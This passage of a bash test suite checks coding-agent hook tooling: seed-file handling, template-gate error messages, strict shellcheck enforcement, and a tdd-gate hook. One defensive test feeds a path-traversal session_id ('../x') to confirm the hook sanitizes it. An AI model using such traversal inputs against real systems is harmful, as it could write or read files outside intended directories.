mkdir -p "$D_FAIL/.claude/memory/claude" "$D_FAIL/.claude/memory/memory.db"
( cd "$D_FAIL" && git init -b master -q )
cp "$WORK/seed-baseline.md" "$D_FAIL/.claude/memory/claude/.seed-baseline.md"
( cd "$D_FAIL" && "$BASH_BIN" "$WORK/seed-db.sh" > "$WORK/d4.out" 2>"$WORK/d4.err" )
RC4=$?
if [ "$RC4" -ne 0 ]; then pass; else fail "D: failed insert rc=$RC4 want non-zero"; fi
if [ -f "$D_FAIL/.claude/memory/claude/.seed-baseline.md" ]; then
  pass
else
  fail "D: seed file removed after a failed insert (want kept for retry)"
fi

######################################################################
# check-hook-templates.sh failure message names the real template source
######################################################################

G_ROOT="$WORK/case-g"
mkdir -p "$G_ROOT/skills/init-orchestration" "$G_ROOT/skills/tdd-gate" "$G_ROOT/commands"
cp "$ROOT/skills/init-orchestration/check-hook-templates.sh" "$G_ROOT/skills/init-orchestration/"
cp "$ROOT/skills/init-orchestration/SKILL.md" "$G_ROOT/skills/init-orchestration/"
: > "$G_ROOT/skills/tdd-gate/SKILL.md"
"$BASH_BIN" "$G_ROOT/skills/init-orchestration/check-hook-templates.sh" > "$WORK/g1.out" 2>"$WORK/g1.err"
RCG=$?
if [ "$RCG" -ne 0 ]; then pass; else fail "G: broken tdd-gate.md rc=$RCG want non-zero"; fi
check_contains "G: tdd-gate failure names skills/tdd-gate/SKILL.md" "$WORK/g1.err" "for 'tdd-gate' from skills/tdd-gate/SKILL.md"
check_not_contains "G: tdd-gate failure does not blame SKILL.md" "$WORK/g1.err" "for 'tdd-gate' from SKILL.md"

######################################################################
# CDT-538 — tdd-gate session_id is validated before it names a file
######################################################################

T_TMP="$WORK/case-t/tmp"
T_REPO="$WORK/case-t/repo"
mkdir -p "$T_TMP" "$T_REPO/src"

run_tdd() { # run_tdd TMPDIR SESSION_ID OUT ERR
  printf '%s' "{\"tool_name\":\"Write\",\"tool_input\":{\"file_path\":\"$T_REPO/src/foo.ts\"},\"session_id\":\"$2\"}" \
    > "$WORK/case-t/stdin.json"
  ( cd "$T_REPO" && PATH="$GRAFT_PATH" TMPDIR="$1" "$BASH_BIN" "$WORK/hooks/tdd-gate.sh" \
    < "$WORK/case-t/stdin.json" > "$3" 2>"$4" )
}

# session_id with a path separator must not name the counter file: the
# sanitized fallback counter is used instead and no '..' file is created.
run_tdd "$T_TMP" "../x" "$WORK/case-t/t1.out" "$WORK/case-t/t1.err"
check_rc "T: traversal session_id rc (1st attempt = hint)" "$?" "0"
if grep -q '^tdd-gate-untrusted-' <<<"$("$LS_BIN" "$T_TMP")"; then
  pass
else
  fail "T: sanitized fallback counter missing (got: $("$LS_BIN" "$T_TMP" | tr '\n' ' '))"
fi
if grep -Fq '..' <<<"$("$LS_BIN" "$T_TMP")"; then
  fail "T: counter file name contains '..'"
else
  pass
fi
if grep -Eq '^(x|\.\.)' <<<"$("$LS_BIN" "$WORK/case-t" 2>/dev/null)"; then
  fail "T: unsanitized session_id escaped the counter directory"
else
  pass
fi
# Same sanitized bucket on a second run (graduated counter still works).
run_tdd "$T_TMP" "../x" "$WORK/case-t/t2.out" "$WORK/case-t/t2.err"
check_rc "T: traversal session_id 2nd run rc (warning)" "$?" "0"
if [ "$(cat "$T_TMP"/tdd-gate-untrusted-* 2>/dev/null)" = "2" ]; then
  pass
else
  fail "T: second attempt did not increment the sanitized counter"
fi

# A well-formed session_id keeps its bucket.
T_TMP2="$WORK/case-t/tmp2"
mkdir -p "$T_TMP2"
run_tdd "$T_TMP2" "01a12844-1589-7033-8bf7-76959da613c9" "$WORK/case-t/t3.out" "$WORK/case-t/t3.err"
check_rc "T: well-formed session_id rc" "$?" "0"
if grep -q '^tdd-gate-01a12844-1589-7033-8bf7-76959da613c9-' <<<"$("$LS_BIN" "$T_TMP2")"; then
  pass
else
  fail "T: well-formed session_id bucket missing (got: $("$LS_BIN" "$T_TMP2" | tr '\n' ' '))"
fi
if grep -q '^tdd-gate-untrusted-' <<<"$("$LS_BIN" "$T_TMP2")"; then
  fail "T: well-formed session_id wrongly sanitized"
else
  pass
fi

######################################################################
# CDT-502 (SPEC-030 R33/R35, AC2/AC3): the template shellcheck pass is
# strict when shellcheck is present — findings fail rc 1 naming every
# offending template with the full findings output; a bare
# `# shellcheck disable=<code>` with no reason fails the same way; a
# reasoned suppression passes; HOOK_TEMPLATE_SHELLCHECK_STRICT is retired.
# The graft cases run the COPIED gate against a generated SKILL.md under
# the pre-farm PATH, so no PATH shim can fake a pass (AC3). Every gated
# template is present in the graft tree (clean stubs except the special
# one), so rc 1 is provably caused by the planted condition, never by a
# missing template. The farm below holds every binary the gate and its
# python3 extractor need and NO shellcheck; it stays for the absent-note
# path (H) and the retirement bite (R) only.
######################################################################

GATE="$ROOT/skills/init-orchestration/check-hook-templates.sh"

# --- H: absent -> OK + note (the farm holds no shellcheck) --------------------
GATE_FARM="$WORK/sc-farm"
path_farm "$GATE_FARM" bash sh python3 sed awk cat mktemp rm chmod dirname basename grep find ls env tr sort head
[ "$?" -eq 0 ] || fail "sc: path_farm refused a non-shellcheck command"

sc_shim() { # sc_shim <dir> <body>
  local d=$1
  mkdir -p "$d"
  { printf '#!/bin/sh\n'; printf '%b\n' "$2"; } > "$d/shellcheck"
  chmod +x "$d/shellcheck"
}

SC_OUT="$WORK/sc.out"
"$BASH_BIN" "$GATE" > "$SC_OUT" 2> "$WORK/h.err"; RCH=$?
check_rc "H: shellcheck absent rc" "$RCH" "0"
check_contains "H: fail-open note" "$WORK/h.err" "note: shellcheck not installed"
check_contains "H: OK contract kept" "$SC_OUT" "templates extractable + bash -n clean"

# --- Graft harness: copied gate + generated templates, REAL shellcheck --------
GRAFT_HOOKS="task-completed stop-review memory-capture bash-compress precompact-rescue rescue-pointer friction-capture escalation-gate"
GRAFT_CLEAN='#!/usr/bin/env bash
# graft stub template (clean)
exit 0'
GRAFT_PLANTED='#!/usr/bin/env bash
# graft stub template (planted SC2034 at warning severity)
cdt_plant_unused=1'
GRAFT_BARE='#!/usr/bin/env bash
# shellcheck disable=SC2086
echo $1'
GRAFT_REASONED='#!/usr/bin/env bash
# shellcheck disable=SC2086 # reason: hook arg arrives pre-split as one token
echo $1'

write_graft_skill() { # write_graft_skill FILE SPECIAL_NAME SPECIAL_BODY
  local file=$1 special=$2 special_body=$3 name body
  : > "$file"
  for name in $GRAFT_HOOKS; do
    body=$GRAFT_CLEAN
    [ "$name" = "$special" ] && body=$special_body
    printf 'create `.claude/hooks/%s.sh` with this content:\n\n```bash\n%s\n```\n\n' "$name" "$body" >> "$file"
  done
}

write_graft_tdd() { # write_graft_tdd FILE
  printf 'create `.claude/hooks/tdd-gate.sh` with this content:\n\n```bash template\n%s\n```\n' "$GRAFT_CLEAN" > "$1"
}

graft_run() { # graft_run SPECIAL_NAME SPECIAL_BODY OUT ERR — sets GRAFT_RC
  local groot="$WORK/graft-tree"
  rm -rf "$groot"
  mkdir -p "$groot/skills/init-orchestration" "$groot/skills/tdd-gate" "$groot/commands"
  cp "$GATE" "$groot/skills/init-orchestration/"
  write_graft_skill "$groot/skills/init-orchestration/SKILL.md" "$1" "$2"
  write_graft_tdd "$groot/skills/tdd-gate/SKILL.md"
  ( cd "$WORK" && PATH="$GRAFT_PATH" "$BASH_BIN" \
      "$groot/skills/init-orchestration/check-hook-templates.sh" > "$3" 2> "$4" )
  GRAFT_RC=$?
  rm -rf "$groot"
}

# The graft cases must hit the real binary: the resolved shellcheck may not
# be a suite-made shim under the hermetic root (AC3: never a PATH-shim pass).
GRAFT_SC=$(PATH="$GRAFT_PATH" command -v shellcheck 2>/dev/null)
case "$GRAFT_SC" in
  "") fail "K: no shellcheck on the graft PATH" ;;
  "$HERMETIC_ROOT"/*) fail "K: shellcheck resolves under the hermetic farm: $GRAFT_SC" ;;
  *) pass ;;
esac

# K0: present + all clean -> OK, no note
graft_run none "$GRAFT_CLEAN" "$WORK/k0.out" "$WORK/k0.err"
check_rc "K0: real shellcheck clean rc" "$GRAFT_RC" "0"
check_contains "K0: OK contract kept" "$WORK/k0.out" "templates extractable + bash -n clean"
check_not_contains "K0: no fail-open note when present" "$WORK/k0.err" "shellcheck not installed"

# K1 (AC3 core): one planted SC2034 finding -> rc 1, stderr names the template
# and carries the full findings output
graft_run bash-compress "$GRAFT_PLANTED" "$WORK/k1.out" "$WORK/k1.err"
check_rc "K1: planted finding rc" "$GRAFT_RC" "1"
check_contains "K1: names the offending template" "$WORK/k1.err" "bash-compress"
check_contains "K1: findings output on stderr" "$WORK/k1.err" "SC2034"

# K2 (R33 bite): bare disable with no reason -> rc 1 naming the template
graft_run bash-compress "$GRAFT_BARE" "$WORK/k2.out" "$WORK/k2.err"
check_rc "K2: bare disable rc" "$GRAFT_RC" "1"
check_contains "K2: names the offending template" "$WORK/k2.err" "bash-compress"

# K3 (R33): reasoned suppression -> no failure
graft_run bash-compress "$GRAFT_REASONED" "$WORK/k3.out" "$WORK/k3.err"
check_rc "K3: reasoned disable rc" "$GRAFT_RC" "0"
check_contains "K3: OK contract kept" "$WORK/k3.out" "templates extractable + bash -n clean"

# --- R: HOOK_TEMPLATE_SHELLCHECK_STRICT is retired (AC2) ----------------------
# Findings shim = present-shellcheck simulation: if the gate still read the
# variable, the strict run would differ from the plain run. Both runs must be
# identical (same rc, same stdout, same stderr) once per-run temp paths are
# normalized away. The byte-diff runs diff via the pre-farm PATH — the AC-A
# farm holds no diff. Static bite: no reference to the variable may remain in
# the gate.
SC_FIND_SHIM="$WORK/sc-find-shim"
sc_shim "$SC_FIND_SHIM" 'echo "x.sh:1:1: error: planted finding"; exit 1'

PATH="$GATE_FARM:$SC_FIND_SHIM" "$BASH_BIN" "$GATE" > "$WORK/r-plain.out" 2> "$WORK/r-plain.err"; RPLAIN=$?
PATH="$GATE_FARM:$SC_FIND_SHIM" HOOK_TEMPLATE_SHELLCHECK_STRICT=1 "$BASH_BIN" "$GATE" > "$WORK/r-strict.out" 2> "$WORK/r-strict.err"; RSTRICT=$?
check_rc "R: findings fail rc (strict contract)" "$RPLAIN" "1"
check_rc "R: strict env rc identical to plain" "$RSTRICT" "$RPLAIN"
norm_r() { # norm_r FILE — strip per-run temp paths before the byte-diff
  sed -e "s|$HERMETIC_ROOT|<hermetic>|g" \
      -e 's|check-hook-templates\.[A-Za-z0-9]\{6\}|check-hook-templates.<mktemp>|g' "$1"
}
if PATH="$GRAFT_PATH" diff -q <(norm_r "$WORK/r-plain.out") <(norm_r "$WORK/r-strict.out") >/dev/null 2>&1 \
  && PATH="$GRAFT_PATH" diff -q <(norm_r "$WORK/r-plain.err") <(norm_r "$WORK/r-strict.err") >/dev/null 2>&1; then
  pass
else
  fail "R: HOOK_TEMPLATE_SHELLCHECK_STRICT=1 changed the gate output"
fi
if grep -q 'HOOK_TEMPLATE_SHELLCHECK_STRICT' "$GATE"; then
  fail "R: gate still references retired HOOK_TEMPLATE_SHELLCHECK_STRICT"
else
  pass
fi

echo
echo "PASS=$PASS FAIL=$FAIL"
[ "$FAIL" -eq 0 ]
